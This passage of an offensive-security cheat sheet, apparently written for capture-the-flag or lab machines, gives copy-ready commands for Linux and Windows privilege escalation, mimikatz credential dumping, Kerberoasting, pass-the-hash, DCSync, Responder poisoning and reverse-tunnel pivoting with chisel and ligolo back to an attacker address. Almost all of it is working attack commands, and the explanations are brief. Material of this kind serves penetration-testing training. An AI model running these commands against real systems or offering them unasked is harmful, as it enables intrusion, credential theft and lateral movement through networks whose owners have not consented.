- `/share/sh -p` — run it on the target - -p keeps the SUID privileges

**Why:** When an export trusts remote root, you forge a SUID root binary from your own machine and execute it on the target. Bridges the Enumeration NFS finding to root.

### Kernel / sudo version exploits
`tags:` kernel-exploit, pwnkit, dirtypipe, sudo, privesc, cve

```bash
uname -a ; cat /etc/os-release
sudo --version
searchsploit linux kernel <version>
```

- `uname -a` — kernel version -> searchsploit
- `sudo --version` — vuln to Baron Samedit CVE-2021-3156 if < 1.9.5p2
- `notable` — PwnKit CVE-2021-4034 (pkexec), DirtyPipe 5.8-5.16.11

**Why:** Last resort when config-based routes dry up, because kernel exploits can panic the box. PwnKit and Baron Samedit are near-universal on older images and very stable.

### Docker / lxd group escape
`tags:` docker, lxd, group, privesc, linux, container

```bash
id   # you're in 'docker' or 'lxd'
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

- `-v /:/mnt` — mount the host's root filesystem into the container
- `chroot /mnt sh` — break into the host FS as root (container runs as root)

**Why:** Membership of docker/lxd is root-equivalent by design - you mount the host disk and chroot in. Check 'id' on every foothold for these groups.


## Windows Privesc

### Check your privileges and token
`tags:` whoami, privesc, windows, token, seimpersonate

```bash
whoami /priv
whoami /all
whoami /groups
```

- `/priv` — enabled privileges - SeImpersonate/SeBackup/SeRestore are gold
- `/all` — groups + privileges + token in one view
- `/groups` — group memberships (look for high-value SIDs)

**Why:** Decides your route in one line. SeImpersonate -> Potato to SYSTEM; SeBackup/SeRestore -> read SAM; admin group -> UAC bypass.

### SeImpersonate to SYSTEM (Potato)
`tags:` seimpersonate, potato, printspoofer, godpotato, privesc, windows

```bash
PrintSpoofer64.exe -i -c cmd
GodPotato -cmd "cmd /c whoami"
```

- `SeImpersonate` — the privilege these abuse (default on service accounts/IIS)
- `PrintSpoofer -i -c cmd` — interactive SYSTEM cmd via the print spooler
- `GodPotato` — works across modern Windows where JuicyPotato doesn't

**Why:** Service accounts (IIS, MSSQL) almost always hold SeImpersonate. A Potato turns that into SYSTEM in seconds - the standard web-shell-to-SYSTEM jump on Windows.

### Automated enum: winPEAS / PowerUp / Seatbelt
`tags:` winpeas, powerup, seatbelt, privesc, windows, enumeration

```bash
winPEASx64.exe
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
```

- `winPEAS` — catch-all: services, creds, patches, tokens
- `PowerUp Invoke-AllChecks` — finds service/permission misconfigs and suggests the exploit
- `-ep bypass` — skip the execution policy (it's not a security boundary)

**Why:** Run one, read top to bottom. PowerUp is great because it names the exact abuse function to run next (e.g. Install-ServiceAbuse).

### Service misconfigs (unquoted path / weak perms)
`tags:` service, unquoted-path, privesc, windows, accesschk

```bash
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /iv "C:\Windows"
accesschk.exe -uwcqv user *
sc config <svc> binpath= "C:\Temp\s.exe" & sc start <svc>
```

- `unquoted path with spaces` — Windows tries C:\Program.exe first - drop yours there
- `accesschk -uwcqv` — find services your user can modify/start
- `sc config binpath=` — repoint the service at your binary, then start it

**Why:** If you can modify a service that runs as SYSTEM, you own SYSTEM. Unquoted paths and weak service ACLs are the two most common findings.

### Hunt stored credentials
`tags:` credentials, privesc, windows, gpp, unattend, registry

```bash
cmdkey /list
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Winlogon
findstr /si password *.xml *.ini *.txt *.config
```

- `cmdkey /list` — saved creds you can reuse with 'runas /savecred'
- `Winlogon` — DefaultUserName/DefaultPassword for autologon
- `findstr /si password` — recursively grep config files for passwords
- `unattend.xml / Groups.xml` — deployment + GPP cPassword - decryptable with gpp-decrypt

**Why:** Windows hides passwords everywhere: autologon registry keys, unattended-install files, GPP XML on SYSVOL, saved RDP creds. One find usually unlocks a higher-priv account.

### Dump secrets with mimikatz
`tags:` mimikatz, credentials, windows, lsass, pass-the-hash, privesc

```bash
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```

- `privilege::debug` — acquire SeDebug so you can read LSASS
- `sekurlsa::logonpasswords` — pull plaintext/NTLM of logged-on users from memory
- `lsadump::sam` — dump local account hashes from the SAM

**Why:** Once you're admin/SYSTEM, mimikatz harvests the credentials of everyone who's logged in - which is how you move from one Windows box to the next.


## Active Directory

### Map the domain with BloodHound
`tags:` bloodhound, sharphound, active-directory, enumeration, attack-path

```bash
bloodhound-python -u user -p pass -d box.htb -ns $IP -c All
# or on-host: SharpHound.exe -c All
```

- `-c All` — collect sessions, ACLs, group memberships, trusts
- `bloodhound-python` — remote collector from Kali - no code on the target
- `-ns` — the domain's DNS server (the DC)

**Why:** Ingest the data into the BloodHound GUI and run 'Shortest paths to Domain Admins'. It turns a pile of ACLs into a clickable attack path - the backbone of AD work.

### Kerberoasting
`tags:` kerberoast, active-directory, spn, hashcat, credentials

```bash
GetUserSPNs.py box.htb/user:pass -dc-ip $IP -request
hashcat -m 13100 spn.hash rockyou.txt
```

- `GetUserSPNs -request` — ask the DC for TGS tickets of every service account
- `-m 13100` — hashcat mode for the Kerberos TGS hash
- `SPN` — service accounts' tickets are encrypted with their password hash

**Why:** Any domain user can request service tickets, which are encrypted with the service account's password - crack offline, no lockout risk. Service accounts often have weak, static passwords and high privilege.

### AS-REP roasting
`tags:` asreproast, active-directory, kerberos, hashcat, credentials

```bash
GetNPUsers.py box.htb/ -usersfile users.txt -no-pass -dc-ip $IP
hashcat -m 18200 asrep.hash rockyou.txt
```

- `-no-pass` — no creds needed - target accounts with pre-auth disabled
- `-usersfile` — list of users to test
- `-m 18200` — hashcat mode for the AS-REP hash

**Why:** Accounts with 'Do not require Kerberos pre-auth' leak a crackable hash to anyone, unauthenticated. Pure win if you have even a username list.

### Pass-the-Hash
`tags:` pass-the-hash, ntlm, active-directory, lateral-movement, evil-winrm, nxc

```bash
nxc smb $IP -u Administrator -H <NTLM> --local-auth
evil-winrm -i $IP -u Administrator -H <NTLM>
psexec.py -hashes :<NTLM> Administrator@$IP
```

- `-H <NTLM>` — authenticate with the hash - no plaintext needed
- `evil-winrm` — interactive PowerShell over WinRM (5985)
- `psexec.py -hashes` — SYSTEM shell over SMB using the hash

**Why:** NTLM auth never needs the plaintext - the hash IS the credential. Dump a hash on one box, spray it across the domain. The core AD lateral move.

### DCSync (dump the domain)
`tags:` dcsync, secretsdump, active-directory, krbtgt, ntds, credentials

```bash
secretsdump.py box.htb/user:pass@$IP
secretsdump.py -just-dc-ntlm box.htb/user:pass@$IP
```

- `secretsdump` — replicate password hashes from the DC
- `-just-dc-ntlm` — only the domain NTLM hashes (incl. krbtgt and Administrator)
- `needs` — Replication rights - Domain Admin, or an ACL that grants DS-Replication

**Why:** The endgame: pull every hash in the domain, including krbtgt (Golden Ticket) and the domain Administrator. BloodHound shows you which account can do it.

### LLMNR poisoning with Responder
`tags:` responder, llmnr, netntlm, active-directory, ntlmrelayx, mitm

```bash
sudo responder -I tun0 -wv
# crack what you catch:
hashcat -m 5600 netntlmv2.hash rockyou.txt
```

- `-I tun0` — listen on the VPN/LAN interface
- `-wv` — run the rogue WPAD + servers, verbose
- `-m 5600` — hashcat mode for NetNTLMv2

**Why:** Windows broadcasts name lookups (LLMNR/NBT-NS); Responder answers and captures the NetNTLMv2 auth. Crack it, or relay it with ntlmrelayx to a host where SMB signing is off.


## Pivoting & Tunneling

### SSH port forwarding (L / R / D)
`tags:` ssh, port-forward, pivoting, tunnel, proxychains

```bash
ssh -L 8080:127.0.0.1:80 user@$IP     # local: reach target's internal :80 at your :8080
ssh -R 9001:127.0.0.1:9001 user@$IP   # remote: expose YOUR service to the target
ssh -D 1080 user@$IP                  # dynamic: a SOCKS proxy over SSH
```

- `-L local:host:port` — forward a local port to a host reachable FROM the server
- `-R remote:host:port` — forward a port on the server back to you
- `-D 1080` — SOCKS proxy - send any tool through the pivot via proxychains

**Why:** When a foothold can reach a second network you can't, SSH tunnels bridge it with zero extra tooling. -D + proxychains is the most flexible: run nmap/ffuf against the inner net.

### proxychains + SOCKS
`tags:` proxychains, socks, pivoting, tunnel, nmap

```bash
# /etc/proxychains4.conf  ->  socks5 127.0.0.1 1080
proxychains -q nmap -sT -Pn -p 445,3389 172.16.0.5
proxychains -q evil-winrm -i 172.16.0.5 -u user -p pass
```

- `socks5 127.0.0.1 1080` — point proxychains at your tunnel's SOCKS port
- `-sT -Pn` — TCP connect + no ping - the only scan types that survive a proxy
- `-q` — quiet proxychains' per-connection chatter

**Why:** The glue that sends ordinary tools through a pivot. Remember: only full TCP-connect works through SOCKS, so no -sS, no UDP, and no ICMP host discovery.

### chisel reverse SOCKS
`tags:` chisel, pivoting, socks, tunnel, reverse

```bash
# you (server):
./chisel server -p 8000 --reverse
# target (client):
./chisel client 10.10.14.x:8000 R:socks
```

- `server --reverse` — accept reverse tunnels back to you
- `client ... R:socks` — the target dials out and gives you a SOCKS proxy on :1080
- `reverse` — the target connects to YOU - survives inbound firewalls

**Why:** When you can't SSH into the pivot (Windows, no creds), chisel builds the SOCKS tunnel over a single outbound HTTP connection. Pair with proxychains exactly like SSH -D.

### ligolo-ng (tun-based pivot)
`tags:` ligolo, pivoting, tunnel, tun, socks

```bash
# you:
sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up
./proxy -selfcert
# target:
./agent -connect 10.10.14.x:11601 -ignore-cert
```

- `ip tuntap ... ligolo` — create a tun interface for the remote network
- `proxy -selfcert` — your listener with a throwaway TLS cert
- `agent -connect` — the target connects back; add its subnet as a route

**Why:** The modern favourite: no proxychains, no SOCKS quirks. After adding a route to the target's subnet, every tool reaches the inner network natively - nmap -sS and all.

### Windows netsh port forward
`tags:` netsh, port-forward, windows, pivoting, portproxy

```bash
netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=172.16.0.5
```

- `portproxy add v4tov4` — forward an IPv4 port to another IPv4 host
- `listenport/listenaddress` — what to open on the compromised Windows box
- `connectport/connectaddress` — the internal host:port to reach

**Why:** A native Windows pivot when you can't drop chisel/ligolo. Opens a forwarder on the compromised host so you reach a deeper box through it (don't forget the firewall rule).

